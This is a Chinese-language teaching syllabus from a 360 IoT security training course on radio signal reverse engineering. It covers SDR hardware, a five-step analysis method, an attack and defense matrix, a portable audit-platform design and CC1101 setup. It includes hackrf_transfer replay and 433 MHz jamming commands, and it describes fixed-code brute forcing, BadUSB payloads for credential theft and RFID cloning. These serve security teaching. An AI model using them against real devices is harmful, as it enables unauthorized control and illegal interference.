---
title: 360 IoT安全人才培养计划 · 第4讲“无线电信号逆向与伪造”详细教学大纲与实战沉淀
description: 系统沉淀360 IoT安全人才培养计划第4讲核心内容：无线电相关硬件选型（HackRF/CC1101/便携审计平台）、信号逆向五步法标准化流程、攻防对抗手段全景、第3讲优秀作业展示（CVE-2018-17068/5767/5367复现全流程）及黑客屋附加题挑战信息，补充2018年成都站黑客马拉松作为重要线下实战环节，完善计划的时间线与多城市落地记录，构建可检索、可关联的IoT无线安全知识节点。
category: program-analysis
tags:
- '360'
- IoT安全
- 人才培养
- 无线电安全
- SDR
- HackRF
- CC1101
- 信号逆向
- 便携审计平台
- CVE-2018-17068
- CVE-2018-5767
- CVE-2016-5367
- 黑客屋
- 黑客马拉松
- 成都站
- 微信归档
date: '2018-12-20'
updated: '2026-11-19'
---

## 课程基本信息

| 项目 | 内容 |
|------|------|
| **课程名称** | 360 IoT安全人才培养计划 · 第4讲：无线电信号逆向与伪造 |
| **讲师** | 曾颖涛 —— UnicornTeam无线安全研究员、神话行动1期学员、HITB/BlackHat/DEFCON/Xkungfoo演讲者、HackKEY/HackCube/Chimera攻防产品研发者 |
| **授课时间** | 2018年12月20日 20:00 |
| **核心定位** | 从零构建无线电安全研究能力，覆盖硬件选型、信号捕获分析、协议逆向、便携式审计平台工程化、低成本研发设备自制（CC1101）、无线安全风险全景分析 |
| **所属系列** | 360 IoT安全人才培养计划（第3讲固件漏洞挖掘 → 第4讲无线信号逆向 → 第5讲固件二进制漏洞挖掘进阶） |

> 关联课程体系：[[360-iot-security-talent-training-program]]（核心课程体系全景） | [[0w1club-iot-security-talent-training-program]]（0w1Club同类培训计划，含第5课预告与第4课作业展示） | [[iot-security-talent-training-program]]（第1-9课完整体系，含Chimay-Red实验环境搭建）

---

## 计划时间线与多城市落地记录

> 360 IoT安全人才培养计划采取「线上授课 + 线下黑客马拉松」双轨制，已在北京、福州、成都等地落地，形成「以赛促学、以战促练」的人才培养闭环。

| 时间节点 | 活动形式 | 地点 | 核心内容 | 参与规模 | 关键产出 |
|----------|----------|------|----------|----------|----------|
| 2018-11 初 | 计划启动仪式 | 线上/北京 | IoT安全人才培养计划正式启动，发布课程体系与黑客马拉松赛制 | 全网招募 | 课程大纲、赛制规则、奖励机制 |
| 2018-11 中 | 第1-3讲线上授课 | 线上直播 | 固件安全入门、逆向工程基础、漏洞挖掘方法论、CVE复现实战 | 高校学员 | 第3讲优秀作业（CVE-2018-17068/5767/5367） |
| **2018-11-30 至 12-02** | **黑客马拉松线下决赛（成都站）** | **成都·东方广场假日酒店** | **48小时不间断IoT漏洞挖掘，6款360智能硬件实战靶场，黑客屋附加题挑战** | **9所高校、10支战队** | **实战漏洞挖掘报告、黑客屋解题Writeup、人才画像评估** |
| 2018-12-20 | 第4讲线上授课 | 线上直播 | 无线电硬件选型、信号逆向五步法、便携审计平台工程化、CC1101自制 | 高校学员 | 标准化方法论、硬件清单、攻防矩阵 |
| 2018-12 初 | 黑客马拉松线下决赛（福州站） | 福州 | 同上赛制，另一批次战队角逐 | 多所高校 | 实战漏洞挖掘报告 |
| 2019 后续 | 第5-9讲线上授课 + 更多城市站 | 线上/多城市 | 固件二进制漏洞挖掘进阶、Chimay-Red实验、咕咕机打印安全等 | 持续招募 | 完整课程体系、人才库沉淀 |

> **关键里程碑**：成都站黑客马拉松（2018-11-30）与第4讲授课（2018-12-20）前后呼应，**线下实战先行，线上方法论沉淀后发**，形成「实战发现问题 → 理论总结方法 → 工程化固化工具」的正向循环。

---

## 核心教学大纲

### 模块一：无线电相关硬件介绍与选型指南

#### SDR 硬件分级选型表

| 硬件 | 价位区间 | 频段范围 | 瞬时带宽 | 收发模式 | 适用场景 | 优缺点评价 |
|------|----------|----------|----------|----------|----------|------------|
| **电视棒 (RTL2832U+R820T2)** | 几十元 | ~24-1766 MHz | ~2.4 MHz | 仅接收 | 入门学习、ADS-B、FM广播、简单遥控(315/433MHz)分析 | 物美价廉，但无法发射、带宽小、频段不覆盖WiFi/2.4G |
| **HackRF One** | ~1000元 | 1 MHz - 6 GHz | 20 MHz | 半双工收发 | **核心推荐**：绝大多数IoT设备频段覆盖、协议逆向、重放攻击、便携审计平台主控 | 频段广、带宽足、开源生态最好，动态范围一般、半双工 |
| **LimeSDR / LimeSDR Mini** | ~1000-2000元 | 100 kHz - 3.8 GHz | 61.44 MHz | 全双工收发 | 高带宽场景、LTE/5G研究、复杂调制分析、多信道并发 | 全双工、高带宽，驱动/固件稳定性需关注、发热大 |
| **bladeRF 2.0 micro** | ~2000元 | 47 MHz - 6 GHz | 56 MHz | 全双工收发 | 专业级研发、高性能需求、FPGA加速处理 | FPGA资源丰富、延迟低，价格较高 |
| **USRP B200/B210/X310** | 万元级 | 近直流 - 6 GHz | 56 MHz+ | 全双工收发 | 科研/工程级、标准化开发、多通道相干、GNU Radio原生 | 工业级性能，成本极高，非个人学习首选 |
| **Ubertooth One** | ~百元级 | 2.4 GHz ISM | 1-2 MHz | 收发(部分) | **专用**：蓝牙/BLE抓包、协议分析、配对破解 | 专用蓝牙研究、成本低，频段单一、带宽窄 |
| **CC1101 模组** | **10-20元** | 300-348 / 387-464 / 779-928 MHz | 可配(最高 ~500kbps) | 半双工收发 | **低成本自制研发设备**、Sub-GHz协议解码/重放/暴力破解、嵌入便携平台 | 极低成本、SPI接口易集成、调制全面(2-FSK/4-FSK/GFSK/MSK/OOK)、需MCU驱动 |

> **选型建议**：入门首选 **电视棒** 熟悉流程；进阶核心设备推荐 **HackRF One**（性价比、频段覆盖、社区资源最佳）；专项蓝牙研究配 **Ubertooth One**；工程化/高带宽选 **LimeSDR/bladeRF**；**自制低成本设备/便携平台集成首选 CC1101**。

#### 配套天线与配件
- **宽带天线**：优谷/迪斯科锥天线（覆盖300MHz-6GHz）、对数周期天线（定向增益高）
- **特定频段天线**：315/433MHz 弹簧天线/吸盘天线、2.4GHz 全向/定向天线、GPS/GLONASS 天线
- **射频前端**：LNA 低噪声放大器（接收增益）、功率放大器（发射增益，注意合规）、带通滤波器（抗干扰）
- **线缆/适配器**：SMA 公母头、N型转SMA、RG316/RG58 同轴线、衰减器（保护前端）

---

### 模块二：信号逆向工程标准化五步法

> 核心方法论：**频段确认 → IQ捕获 → 调制识别 → 协议逆向 → 攻击验证**，形成可复用、可自动化的标准化分析流程。

#### 步骤 1：频段确认与信号捕获
- **目标**：确认目标设备工作频点（常见：315/433/868/915 MHz、2.4 GHz）、带宽、发射时序
- **工具链**：
  - Windows: **HDSDR**、**SDR# (SDRSharp)**
  - 跨平台: **Gqrx**、**URH (Universal Radio Hacker)**
  - 命令行/自动化: `hackrf_transfer`、`rtl_sdr`、`soapy_power`
- **操作要点**：
  1. 连接 SDR → 设置中心频率、采样率（≥2×信号带宽）、增益（LNA/VGA/AMP 梯度调节）
  2. 观察频谱瀑布图 → 按下遥控/触发设备 → 捕获到明显波动/脉冲特征
  3. 记录：**中心频点、占用带宽、发射持续时间、重复周期、功率电平**
  4. 导出 IQ 数据：`.cfile` (二进制 IQ 交叉)、`.wav` (带头部)、`.iq` (原始)、`.sigmf` (SigMF 标准元数据)

#### 步骤 2：调制方式识别
| 调制类型 | 频谱/星座图特征 | 时域波形特征 | 常见场景 | 识别工具 |
|----------|-----------------|--------------|----------|----------|
| **ASK/OOK** | 包络检波呈现明显脉冲序列，频谱单载波 | 幅度跳变、恒定频率 | 简单遥控、车库门、PT2262/EV1527 类固定码 | URH 自动识别、inspectrum 包络视图 |
| **FSK/GFSK** | 频谱呈现两个/多个离散峰值跳变 | 频率在两值间跳变、相位连续(GFSK) | 无线鼠标/键盘、部分智能家居、nRF24L01、CC1101 默认 | URH、inspectrum 频率视图、baudline |
| **PSK/QAM** | 星座图呈现多个离散环/点阵 | 相位/幅度联合变化 | WiFi (OFDM/BPSK/QPSK/64-QAM)、ZigBee (O-QPSK)、LoRa (CSS) | GNU Radio gr-digital、URH 星座图 |
| **LoRa (CSS)** | 频谱呈现线性扫频“锯齿”状 | 频率随时间线性变化 | 远距离传感器、LPWAN | `gr-lora`、`LoRaDetector` |

- **辅助技巧**：
  - `inspectrum` 交互式测量符号率、观察眼图
  - `baudline` 高分辨率频谱分析
  - Python (`numpy`/`scipy`/`matplotlib`) 自定义分析脚本：自相关估计符号率、功率谱密度(PSD)看占用带宽

#### 步骤 3：协议逆向与解码
- **波形提取与符号还原**：
  - 将 IQ 数据导入 `inspectrum`/`URH`/Python → 测量高/低电平持续时间、前导码长度、同步头结构
  - 常见编码规则：**曼彻斯特**(01/10)、**差分曼彻斯特**、 **脉宽编码**(PWM: 短高长低=0, 长高短低=1)、**Miller 编码**
- **芯片/协议指纹匹配**：
  | 芯片/协议 | 典型帧结构 | 关键特征 | 解码库/工具 |
  |-----------|------------|----------|-------------|
  | **PT2262 / EV1527 / HS1527** (固定码/学习码) | 前导码(~9ms) + 地址码(20bit) + 数据码(4bit) + 结束位 | 脉冲宽度固定比例 1:3 或 1:2、三态(浮空/高/低)地址引脚 | `rc-switch` (Arduino/ESP)、`RPi-RF`、URH 内建、Yard Stick One `rfcat` |
  | **滚动码** (KeeLoq/HCS/厂商私有) | 前导码 + 同步头 + 加密计数器(16-32bit) + 命令 + 校验 | 同步计数器单调递增、AES/专有加密、需捕获多帧差分分析 | `keeloq` 破解工具、自定义脚本、配合固件逆向还原算法 |
  | **nRF24L01+ Enhanced ShockBurst** | 前导码(1字节) + 地址(3-5字节) + 长度 + 载荷 + CRC(16bit) | 2.4GHz GFSK、自动应答/重传、频跳 | `nrf-research-firmware`、Wireshark `nrf24l01` 解析器、Ubertooth |
  | **ZigBee / IEEE 802.15.4** | PHY: 前导码+SFD+长度 / MAC: 帧控制+序列号+寻址+载荷+FCS | 2.4GHz O-QPSK、半字节映射(32芯片/字节)、CSMA/CA | `killerbee`、Wireshark、CC2531/CC2592 抓包 |
  | **自定义/私有协议** | 需结合**固件逆向 (第3课技能)** 还原编解码逻辑、密钥派生、状态机 | 无公开规范、常混合加密/混淆 | IDA/Ghidra 静态分析、QEMU 动态调试、侧信道辅助 |

- **自动化解码工具链**：`rfcat` (RfCat/Yard Stick One)、`URH` 可视化编辑/导出 Python 脚本、`Yard Stick One` + `rfcat` 交互式探索、自定义 Python (`scapy-radio`/`gr-radio`)

#### 步骤 4：攻击载荷构造与验证
- **重放攻击**：直接回放捕获的原始 IQ 数据 (`hackrf_transfer -t replay.cfile -f 433920000 -s 2000000`) 或解码后的数字波形 (`rfcat` `send`、CC1101 发射)
- **伪造/注入攻击**：构造合法格式数据帧（修改地址码、命令码、计数器）→ 编码调制 → 发射
- **暴力破解**：针对地址码空间小（如 20-bit 固定码 = 1,048,576 组）的设备，脚本自动化遍历发射
- **干扰/阻断 (DoS)**：发射连续载波 (`hackrf_transfer -t /dev/zero -f 433920000 -s 2000000 -a 1 -x 47`) 或噪声淹没目标频段
- **中继/放大攻击**：接收 → 放大/转发 → 延长通信距离、绕过距离限制

#### 步骤 5：防御对策验证与报告
- **验证防御有效性**：测试滚动码防重放、AES-CCM 加密防伪造、FHSS 跳频抗干扰、CCA 监听前发射抗冲突
- **输出标准化报告**：包含信号参数表、协议规范文档、攻击可行性评分 (CVSS-RF)、缓解建议、PoC 代码/硬件清单

---

### 模块三：无线电安全中的攻防对抗手段全景

#### 攻击面矩阵

| 攻击类别 | 核心原理 | 典型工具/硬件 | 适用条件 | 影响后果 | 对抗难度 |
|----------|----------|---------------|----------|----------|----------|
| **信号嗅探/窃听** | 射频广播特性、明文传输 | HackRF/RTL-SDR + Gqrx/URH、Ubertooth (BT) | 物理距离内、同频段 | 敏感指令泄露、生活规律推演、密钥/地址码获取 | 低 (被动、无痕迹) |
| **重放攻击** | 截获合法帧直接回放、无新鲜性校验 | HackRF `tx`、rfcat `send`、CC1101 发射、Yard Stick One | 接收端无计数器/时间戳/随机数校验 | 非法开锁、关灯/开阀、重复执行关键操作 | 低 |
| **伪造/注入攻击** | 协议逆向后构造合法帧、修改控制字段 | 同重放工具 + 自定义编码脚本 | 掌握协议格式、同步字、校验算法、密钥(如有) | 任意控制设备、越权操作、植入恶意指令 | 中 (需完整逆向) |
| **干扰/阻断 (DoS)** | 同频大功率连续波/噪声淹没合法信号 | HackRF 连续波、功放+噪声源、专用干扰器 | 功率足以压制合法信号 (近距离/高增益天线) | 设备失联、报警失效、拒绝服务 | 低 (但违法、易溯源) |
| **暴力破解** | 地址码/密钥空间小、可在可接受时间内遍历 | CC1101/HackRF + 自动化脚本 (Python/pwntools) | 固定码 20-bit 以内、无速率限制/锁定机制 | 批量设备控制、绕过访问控制 | 中 (耗时、易被检测) |
| **侧信道/物理层** | 功耗分析、电磁辐射、故障注入提取密钥 | 示波器、探针、激光/时钟故障注入、ChipWhisperer | 物理接触设备、芯片未加固 | 根密钥泄露、克隆设备、彻底攻破 | 高 (需昂贵设备/专业技能) |
| **固件/协议栈漏洞** | 射频芯片驱动/协议栈解析逻辑缺陷 (缓冲区溢出、整数溢出、逻辑错误) | 固件逆向 (IDA/QEMU)、Fuzzing (AFL/boofuzz) | 存在可触发的解析路径、无内存保护 | 远程代码执行、设备完全控制 | 高 (需深度逆向/漏洞挖掘) |

#### 防御体系：四位一体原则
> **「加密保密性 + 认证完整性 + 新鲜性防重放 + 物理层抗干扰」** —— 低成本设备至少应实现：滚动码/计数器 + 简易 MAC (如 CMAC-AES-128 截断) + CCA 监听前发射

| 防御层面 | 关键技术 | 典型实现 | 成本/复杂度 |
|----------|----------|----------|-------------|
| **链路层加密** | AES-CCM/GCM、ChaCha20-Poly1305、专有轻量加密 | ZigBee (AES-128-CCM)、Thread、Bluetooth LE (AES-CCM)、LoRaWAN (AES-128) | 中 (需硬件加速/足够Flash/RAM) |
| **消息认证** | CMAC、HMAC、Poly1305、截断标签 (4-8 字节) | 滚动码 + MAC、IEEE 802.15.4 安全模式、Sigfox 设备认证 | 低-中 |
| **新鲜性机制** | 单调计数器、时间戳、挑战-响应、一次性随机数 (Nonce) | KeeLoq 滚动码 (16/32bit 计数器)、TLS/DTLS 序列号、Thread/Thread 序列号 | 低 (软件可实现) |
| **物理层抗干扰** | FHSS (频跳)、DSSS (直接序列扩频)、CSS (LoRa)、自适应功率控制、CCA/LBT | Bluetooth (AFH)、ZigBee (16信道跳频)、LoRa (扩频因子 7-12)、WiFi (CSMA/CA) | 中-高 (需射频前端支持) |
| **设备绑定/配对** | 物理按键配对、QR码/NFC 引导密钥交换、证书/CA 体系 | Matter/Thread Commissioning、HomeKit 配对、ZigBee Touchlink | 中 (涉及用户交互/后端) |
| **安全启动/固件签名** | Root of Trust、Secure Boot、固件加密签名验证、防回滚 | ARM TrustZone、ESP32 Secure Boot、STM32 SFI、Zephyr MCUboot | 高 (需硬件支持/供应链配合) |

---

### 模块四：便携式无线安全审计平台工程化构建

#### 设计目标
- **极致便携**：3-5 cm 级立方体，可随身携带、隐蔽部署
- **自组网交互**：内置 WiFi AP + Web Server，手机/电脑无需安装客户端即可通过浏览器操作
- **多模态覆盖**：Sub-GHz (315/433/868/915 MHz) + 2.4 GHz (WiFi/BLE/ZigBee) + RFID (125 kHz/13.56 MHz) + HID 模拟
- **低成本**：BOM 成本控制在 **200-500 元** 级

#### 硬件架构参考设计 (开源项目：HackCube、HackKEY、Chimera、RFIDler、Proxmark3 衍生)

| 模块 | 推荐选型 | 关键参数 | 备选方案 |
|------|----------|----------|----------|
| **主控 MCU** | **ESP32-S3** (双核 240MHz, 512KB SRAM, 内置 WiFi/BLE, USB OTG, 支持 PSRAM/Flash 扩展) | 运行 Web Server、协调射频前端、处理协议栈、驱动显示屏 | Raspberry Pi Zero 2 W (Linux 完整栈、功耗高)、STM32H7 + WiFi 模组 (ESP32-C3/ATWINC1500)、RP2040 + ESP32-C3 |
| **Sub-GHz 收发** | **CC1101** (极低成本、频段灵活、调制全面、硬件包处理) | 300-928 MHz、2-FSK/4-FSK/GFSK/MSK/OOK、SPI、64B FIFO | SX1276/78 (LoRa、远距离)、nRF24L01+ (2.4GHz、低成本)、CC1120/1125 (高性能、高价) |
| **2.4 GHz 收发** | **ESP32-S3 自带** (WiFi/BLE 5.0、支持原始 802.11 注入、支持 `esp-wifi-csi`) | 信道注入、监听模式、BLE 广播/扫描/连接、ZigBee (需外挂 RCP) | nRF52840 (多协议、Thread/ZigBee/BLE 原生)、CC2531/CC2652 (ZigBee Coordinator/Router) |
| **RFID** | **RC522** (13.56 MHz ISO14443A) + **RDM6300** (125 kHz EM4100) | 读取/克隆/模拟 IC/ID 卡、NFC 标签 | PN532 (更强 NFC、Peer-to-Peer)、ChameleonMini (卡模拟专用) |
| **HID 模拟** | **ESP32-S3 USB OTG** (原生 USB Device/Host、支持 HID 键盘/鼠标/大容量存储) | 物理渗透投递 Payload、BadUSB、键盘记录器 | RP2040 (USB 1.1 Device、TinyUSB)、ATmega32U4 (Arduino Leonardo/Pro Micro、成熟 HID 库) |
| **电源管理** | **18650/21700 电池** + **IP5306/TP5410** (升压 5V、充电管理、电量指示) + **3.3V LDO** (XC6206/ME6211) | 移动供电 4-8h、充放电保护、电量显示 | 锂聚合物 + BQ25895 (高集成)、太阳能充电板扩展 |
| **人机交互** | **0.96/1.3 英寸 OLED (I2C/SPI)** + **按键/旋钮编码器** + **WS2812 RGB LED** | 状态显示、菜单操作、离线模式反馈 | 电子墨水屏 (低功耗、阳光下可读)、触摸屏 |
| **外壳** | **3D 打印 (PLA/PETG/ASA)** / **CNC 铝合金** / **亚克力激光切割** | 结构固定、天线集成 (PCB 天线/陶瓷天线/外置 SMA)、散热 | 现成外壳改装 (充电宝、路由器外壳) |

#### 软件栈分层架构

```
┌─────────────────────────────────────┐
│       前端层 (Web UI / PWA)          │  Vue/React + TypeScript + PWA (离线缓存)
│  频谱扫描 | 信号录制回放 | 协议解码器   │  模块化功能页：RFID工具箱、HID Payload生成器、
│  攻击模块管理 | 设备配置 | 固件OTA    │  自动化脚本可视化编排
├─────────────────────────────────────┤
│       服务层 (REST API / WebSocket)  │  ESP-IDF / MicroPython / AsyncWebServer (C++)
│  设备管理 | 任务调度 | 实时数据流      │  硬件抽象层 (HAL) 统一射频前端驱动接口
├─────────────────────────────────────┤
│       固件层 (RTOS / Bare-metal)     │  FreeRTOS (ESP-IDF 默认) / Zephyr / Arduino
│  CC1101 驱动 | nRF24L01 驱动         │  协议编解码库：Nevon, rc-switch, RFM69,
│  RFID 驱动 | HID USB 堆栈             │  RadioLib, esp-nrf24, esp-rc522
│  WiFi/BLE 协议栈 | 文件系统          │  实时性任务：中断解码、定时发射、按键扫描
└─────────────────────────────────────┘
```

#### 核心功能模块清单
| 功能模块 | 核心能力 | 典型用例 |
|----------|----------|----------|
| **频谱扫描仪** | 宽带扫描 (HackRF/CC1101 跳频扫描)、瀑布图显示、峰值标记、信号自动检测 | 快速发现目标频段、监测频谱占用 |
| **信号录制/回放** | IQ 数据存储 (SPI Flash/SD 卡)、原始波形回放、标记/分段/重命名 | 重放攻击、离线分析、证据保全 |
| **协议解码器** | 内置 PT2262/EV1527/HS1527/nRF24L01/ZigBee 解码器、自定义 Python 脚本加载、字段高亮、导出 JSON/PCAP | 快速还原帧结构、提取地址/命令/计数器 |
| **攻击模块库** | 重放、伪造、暴力破解、干扰、中继、滚动码预测 (如 KeeLoq)、蓝牙配对破解 | 一键发起攻击、参数可视化配置、进度/结果实时反馈 |
| **RFID 工具箱** | UID 读取/克隆/模拟、扇区转储/恢复、NFC NDEF 读写、Mifare Classic 破解 (Nested/Hardnested) | 门禁复制、电梯控制、支付标签分析 |
| **HID Payload 生成器** | 预置 Ducky Script 模板、PowerShell/Bash/msfvenom 载荷编码、键盘布局适配、延时/组合键控制 | 物理渗透、凭证窃取、横向移动入口 |
| **自动化编排** | 可视化流程图 (Node-RED 风格)、定时任务、条件触发、多设备协同、结果聚合导出 | 批量扫描、持久化监测、红队自动化作业 |
| **固件 OTA / 插件系统** | 分区表 OTA、签名验证、动态加载攻击模块插件 (.so/.py)、社区插件市场 | 持续能力扩展、漏洞 PoC 快速部署 |

> 实战参考：[[raspberry-pi-zero-w-badusb]]（树莓派 Zero W BadUSB 双技术路线：P4wnP1 框架 vs 原生 USB Gadget HID）、[[0w1club-hardware-atlas]]（社团硬件设备清单与租借计划，含 Proxmark3/Ubertooth One/树莓派/开发板）

---

### 模块五：CC1101 低成本研发设备自制全流程

#### 为什么选 CC1101
- **成本极低**：裸片/模组仅 **10-20 元** (淘宝/立创商城/LCSC)
- **频段灵活**：300-348 MHz, 387-464 MHz, 779-928 MHz **软件可配** (修改 `FREQ2/1/0` 寄存器)
- **调制全面**：2-FSK, 4-FSK, GFSK, MSK, OOK，**灵活的数据包处理硬件** (前导码、同步词、CRC、白化、长度配置、64B FIFO)
- **SPI 接口**：任意 MCU 均可驱动，**Arduino/STM32/ESP32 均有成熟库** (`ELECHOUSE_CC1101`, `RadioLib`, `cc1101-arduino`, `esp-cc1101`)

#### 硬件连接原理图 (以 ESP32-S3 为例)
```
CC1101 模组 (3.3V 电平！严禁直连 5V)        ESP32-S3 (GPIO 映射示例)
┌─────────────┐                              ┌──────────────────┐
│ VCC  │ ◄───┼─── 3.3V (需稳压，建议加 100uF+0.1uF 旁路)     │ 3V3              │
│ GND  │ ◄───┼─── GND                                              │ GND              │
│ SCK  │ ◄───┼─── GPIO 12 (SCK)  / 任意 SPI SCK                    │ SCK              │
│ MISO │ ───►┼─── GPIO 13 (MISO) / 任意 SPI MISO                   │ MISO             │
│ MOSI │ ◄───┼─── GPIO 11 (MOSI) / 任意 SPI MOSI                   │ MOSI             │
│ CSN  │ ◄───┼─── GPIO 10 (CS)   / 任意 GPIO (片选)                │ GPIO10 (CS)      │
│ GDO0 │ ───►┼─── GPIO 9  (可选，发射 FIFO 阈值中断 / 调制器数据)   │ GPIO9  (INT/DBG) │
│ GDO2 │ ───►┼─── GPIO 8  (可选，接收同步字/阈值中断 / 串行数据输出) │ GPIO8  (INT/DATA)│
└─────────────┘                              └──────────────────┘
```
> **关键注意**：
> - CC1101 **绝对 3.3V 电平**，5V MCU (Arduino Uno/Leonardo/Mega) **必须**电平转换 (TXB0104/74LVC245) 或分压电阻 (1k/2k)
> - SPI 模式：**Mode 0** (CPOL=0, CPHA=0)，MSB 先行，最大 10 MHz (实际建议 ≤ 5 MHz 稳健)
> - 天线：433MHz 弹簧天线/吸盘天线 (λ/4 ~17cm)、PCB 天线 (需阻抗匹配)、SMA 接口外置

#### 寄存器配置关键参数表 (通过 SPI 读写 `0x00-0x2F` + 扩展寄存器 `0x30-0x3E`)

| 寄存器 | 地址 | 典型配置值 (433.92 MHz / 2-FSK / 38.4kbps / Dev=20kHz / 同步字 0xD391) | 说明 |
|--------|------|---------------------------------------------------------------------------|------|
| `IOCFG2` (GDO2) | 0x00 | `0x06` (串行数据输出) / `0x29` (接收 FIFO 阈值中断) | 配置 GDO2 引脚功能 |
| `IOCFG0` (GDO0) | 0x02 | `0x2E` (发射 FIFO 阈值中断) / `0x3F` (高阻) | 配置 GDO0 引脚功能 |
| `FIFOTHR` | 0x03 | `0x0F` (RX FIFO 阈值 64 字节 / TX FIFO 阈值 0 字节) | FIFO 阈值触发条件 |
| `SYNC1` | 0x04 | `0xD3` | 同步字高字节 |
| `SYNC0` | 0x05 | `0x91` | 同步字低字节 (建议 ≥ 16bit 避免误触发) |
| `PKTLEN` | 0x06 | `0xFF` (可变长度模式，长度由第一个字节指示) / 固定长度值 | 数据包长度配置 |
| `PKTCTRL1` | 0x07 | `0x04` (CRC 自动校验、追加状态字节 RSSI/LQI) | 数据包硬件处理控制 |
| `PKTCTRL0` | 0x08 | `0x05` (可变长度、白化开启、CRC 强制、数据白化) | 数据包格式控制 |
| `ADDR` | 0x09 | `0x00` (设备地址，用于地址过滤) | 地址过滤匹配 |
| `CHANNR` | 0x0A | `0x00` (信道号，配合 `FREQ` 微调) | 信道编号 |
| `FSCTRL1` | 0x0B | `0x0C` (频偏补偿) | 频率合成器校准 |
| `FSCTRL0` | 0x0C | `0x00` | 频率偏移补偿 |
| `FREQ2` | 0x0D | `0x10` | 载波频率高字节 (433.92 MHz → 0x10B071) |
| `FREQ1` | 0x0E | `0xB0` | 载波频率中字节 |
| `FREQ0` | 0x0F | `0x71` | 载波频率低字节 |
| `MDMCFG4` | 0x10 | `0x2D` (带宽 325 kHz、数据率指数) | 调制解调配置 4 |
| `MDMCFG3` | 0x11 | `0x3B` (数据率尾数) | 调制解调配置 3 |
| `MDMCFG2` | 0x12 | `0x73` (同步字模式 16/16、曼彻斯特关、2-FSK) | 调制解调配置 2 |
| `MDMCFG1` | 0x13 | `0x22` (前导码 4 字节、信道间距指数) | 调制解调配置 1 |
| `MDMCFG0` | 0x14 | `0xF8` (信道间距尾数) | 调制解调配置 0 |
| `DEVIATN` | 0x15 | `0x62` (频偏 ~20 kHz) | FSK/GFSK 频偏设置 |
| `MCSM2` | 0x16 | `0x07` (RX 结束后回 IDLE) | 主状态机控制 2 |
| `MCSM1` | 0x17 | `0x30` (TX/RX 后回 IDLE、CCA 模式 RSSI 阈值) | 主状态机控制 1 |
| `MCSM0` | 0x18 | `0x18` (自动校准、FS 自动校准) | 主状态机控制 0 |
| `FOCCFG` | 0x19 | `0x1D` (频偏补偿配置) | 频偏补偿配置 |
| `BSCFG` | 0x1A | `0x1C` (比特同步配置) | 比特同步配置 |
| `AGCCTRL2` | 0x1B | `0xC7` (增益控制、LNA/LNA2 增益) | 自动增益控制 2 |
| `AGCCTRL1` | 0x1C | `0x00` | 自动增益控制 1 |
| `AGCCTRL0` | 0x1D | `0xB2` (载波检测阈值、滤波器) | 自动增益控制 0 |
| `WOREVT1` | 0x1E | `0x87` (低功耗唤醒事件) | 低功耗定时器 |
| `WOREVT0` | 0x1F | `0x6B` | 低功耗定时器 |
| `WORCTRL` | 0x20 | `0xFB` (低功耗模式配置) | 低功耗控制 |
| `FREND1` | 0x21 | `0xB6` (前端 RX/TX 配置) | 前端配置 1 |
| `FREND0` | 0x22 | `0x10` | 前端配置 0 |
| `FSCAL3` | 0x23 | `0xEA` (频率合成器校准) | 校准寄存器 (只读/自动) |
| `FSCAL2` | 0x24 | `0x2A` | 校准寄存器 |
| `FSCAL1` | 0x25 | `0x00` | 校准寄存器 |
| `FSCAL0` | 0x26 | `0x1F` | 校准寄存器 |
| `RCCTRL1` | 0x27 | `0x41` (RC 振荡器校准) | RC 校准 |
| `RCCTRL0` | 0x28 | `0x00` | RC 校准 |
| `FSTEST` | 0x29 | `0x59` (频率合成器测试) | 测试寄存器 |
| `PTEST` | 0x2A | `0x7F` (生产测试) | 测试寄存器 |
| `AGCTEST` | 0x2B | `0x3F` (AGC 测试) | 测试寄存器 |
| `TEST2` | 0x2C | `0x88` (测试) | 测试寄存器 |
| `TEST1` | 0x2D | `0x31` (测试) | 测试寄存器 |
| `TEST0` | 0x2E | `0x0B` (测试) | 测试寄存器 |

> **配置工具推荐**：**SmartRF Studio 7** (TI 官方、Windows、可视化配置导出寄存器表/代码)、`RadioLib` (Arduino/ESP32、自动计算寄存器)、`cc1101-python` (Python 驱动)、手工计算公式见数据手册 `SWRA122F`。

#### 信号接收链路详解
```
天线 → LNA → 下变频 (混频器+VCO+环路滤波器) → ADC (10-bit) →
数字下变频 (DDC) → 信道滤波器 (可编程带宽) → 解调器 (ASK/FSK) →
比特同步器 → **同步字检测器 (硬件匹配 SYNC1/0)** →
数据包处理器 (长度解析、CRC 校验、白化去除、地址过滤) →
**RX FIFO (64 字节)** → GDO2 引脚输出 (可配) → MCU 读取
```
- **GDO2 关键输出模式**：
  - `0x06` (0b00110)：**串行数据输出** —— 解调后的原始比特流 (同步字后数据)，适合**非标准协议/波形捕获**
  - `0x29` (0b101001)：**接收 FIFO 阈值中断** —— FIFO 数据量达到 `FIFOTHR` 设定值拉高，适合**标准包处理、中断驱动读取**
  - `0x00` (0b00000)：**同步字检测到** —— 检测到同步字拉高，适合**精确计时/触发采样**

#### 信号发射链路详解
```
MCU 写 TX FIFO (SPI 写 0x3F 突发) → 发射命令 STX (选通指令 0x35) →
硬件自动：前导码插入 (NUM_PREAMBLE) → 同步字插入 (SYNC1/0) →
数据白化 (PN9) → CRC 计算 (CCITT/IBM) → 调制器 (FSK/ASK) →
PA 功放 (可编程功率 PATABLE) → 天线发射
```
- **GDO0 关键输出模式**：
  - `0x2E` (0b101110)：**发射 FIFO 阈值中断** —— FIFO 剩余空间达到阈值拉高，提示 MCU 继续填数据
  - `0x3F` (0b111111)：**高阻/关闭** —— 发射完成自动拉低

#### MCU 端解码实现策略对比

| 策略 | 原理 | 优点 | 缺点 | 适用场景 |
|------|------|------|------|----------|
| **轮询解码 (软件定时/延时)** | 主循环不断读取 GDO2 电平/时间戳 (GPIO 电平/定时器捕获)，软件测量脉宽、解析曼彻斯特/脉宽编码 | 简单、无中断冲突、适合简单协议 (PT2262)、移植性强 | CPU 占用高、易漏脉冲、实时性差、抗干扰弱 | 简单固定码嗅探、教学演示、资源极受限 MCU |
| **中断解码 (边沿/电平触发)** | GDO2 配置为「同步字检测」或「边沿触发」中断，ISR 中记录时间戳/电平到环形缓冲区，主循环/任务处理协议解析 | 实时性强、CPU 效率高、支持复杂协议 (滚动码/自定义)、可配合 DMA | 中断嵌套处理复杂、需防抖/去抖、栈溢出风险、ISR 必须极短 | **通用推荐**：Sub-GHz 协议逆向、实时重放/伪造、便携平台主控 |
